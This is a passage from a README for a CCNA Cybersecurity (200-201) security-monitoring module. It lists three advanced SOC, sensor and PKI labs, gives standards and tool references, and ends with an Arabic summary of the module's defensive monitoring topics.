| [02-11 SOC shift capstone](labs/ccnacbr-lab-02-11-soc-shift-multi-stage-intrusion/README.md) | Advanced | 2.1, 2.2.a–g, 2.4.a–f, 2.5–2.9 | Separate a multi-stage intrusion from approved activity; fix a handover and suppressions |
| [02-12 Visibility architecture and sensor troubleshooting](labs/ccnacbr-lab-02-12-visibility-architecture-sensor-troubleshooting/README.md) | Advanced | 2.2.a–g, 2.3.a–h, 2.4.a–f | Measure and fix SPAN, flow export, NAT, LB and time-sync faults |
| [02-13 PKI incident and TLS interception](labs/ccnacbr-lab-02-13-pki-incident-tls-interception/README.md) | Advanced | 2.5, 2.10, 2.11.a–e | Tell approved inspection, malicious MITM and mis-issuance apart; investigate a tampered trust store |

### References

- Cisco 200-201 CCNACBR exam page: <https://www.cisco.com/site/us/en/learn/training-certifications/exams/cbrops.html>
- RFC 7011 — IPFIX protocol: <https://www.rfc-editor.org/rfc/rfc7011>
- RFC 3954 — Cisco NetFlow version 9: <https://www.rfc-editor.org/rfc/rfc3954>
- RFC 8446 — TLS 1.3: <https://www.rfc-editor.org/rfc/rfc8446>
- RFC 5280 — X.509 certificate and CRL profile: <https://www.rfc-editor.org/rfc/rfc5280>
- RFC 8996 — Deprecating TLS 1.0 and 1.1: <https://www.rfc-editor.org/rfc/rfc8996>
- RFC 7208 / 6376 / 7489 — SPF, DKIM, DMARC: <https://www.rfc-editor.org/rfc/rfc7489>
- OWASP Top 10 and cheat sheets (SQLi, XSS, command injection): <https://owasp.org/www-project-top-ten/>
- MITRE ATT&CK — Command and Control, Exfiltration, Defense Evasion: <https://attack.mitre.org/>
- Suricata documentation: <https://docs.suricata.io/en/latest/>
- Wireshark display filter reference: <https://www.wireshark.org/docs/dfref/>
- NIST SP 800-92 — Guide to Computer Security Log Management: <https://csrc.nist.gov/pubs/sp/800/92/final>

## ملخص بالعربية

تغطي هذه الوحدة المجال الثاني من امتحان CCNA Cybersecurity (200-201) وهو **المراقبة الأمنية**. نبدأ بالتفريق بين
**سطح الهجوم** (كل ما يستطيع المهاجم الوصول إليه من منافذ وخدمات وحسابات) و**الثغرة** (الضعف القابل للاستغلال في
أحدها). ثم نتعرف على البيانات التي تنتجها تقنيات المراقبة: التقاط الحزم الكامل بـ **tcpdump**، وسجلات التدفق
**NetFlow/IPFIX**، وسجلات الجدار الناري التقليدي ذي الحالة، والجدار الناري من الجيل التالي الذي يضيف التطبيق
والمستخدم ودرجة الخطر، و**رؤية التطبيقات والتحكم بها (AVC)**، وتصفية محتوى الويب والبريد الإلكتروني. ونشرح كيف تؤثر
تقنيات مثل **قوائم التحكم بالوصول وNAT/PAT والأنفاق وTor والتشفير وP2P والتغليف وموازنة الأحمال** على رؤية البيانات،
وأين نضع المستشعر وأي سجل يعوّض ما فُقد. ونستخدم أنواع البيانات الستة: الحزم الكاملة، وبيانات الجلسات، وبيانات
المعاملات، والبيانات الإحصائية، والبيانات الوصفية، وبيانات التنبيهات، كلٌّ في موضعه. ثم ندرس **هجمات الشبكة**
(المعتمدة على البروتوكول، وحجب الخدمة DoS وDDoS والانعكاس والتضخيم، والرجل في المنتصف)، و**هجمات تطبيقات الويب**
(حقن SQL وحقن الأوامر والبرمجة عبر المواقع XSS)، و**الهندسة الاجتماعية** اليدوية والمدعومة بالذكاء الاصطناعي التوليدي
حيث لم تعد جودة النص دليلاً، و**هجمات الأجهزة الطرفية** (تجاوز سعة المخزن المؤقت، والقيادة والتحكم C2، والبرمجيات
الخبيثة، وبرامج الفدية). ونصطاد أساليب **التهرب والتمويه**: الأنفاق عبر DNS وICMP، والتشفير، والوكلاء، والترميز
بـ base64. وأخيراً نفهم أثر **الشهادات الرقمية** على الأمن: البنية التحتية للمفاتيح العامة PKI، وتقاطع المفتاحين
العام والخاص، والتشفير المتماثل وغير المتماثل، ونتعرف على مكونات الشهادة: **مجموعة الشيفرات، وشهادة X.509، وتبادل
المفاتيح، وإصدار البروتوكول، ومعايير PKCS**، ونميّز بين خطأ إعداد عادي وهجوم الرجل في المنتصف. تتدرج المعامل الثلاث
عشرة من المستوى الأساسي إلى المتقدم، وكلها تعمل على بيانات اصطناعية في بيئة معزولة.
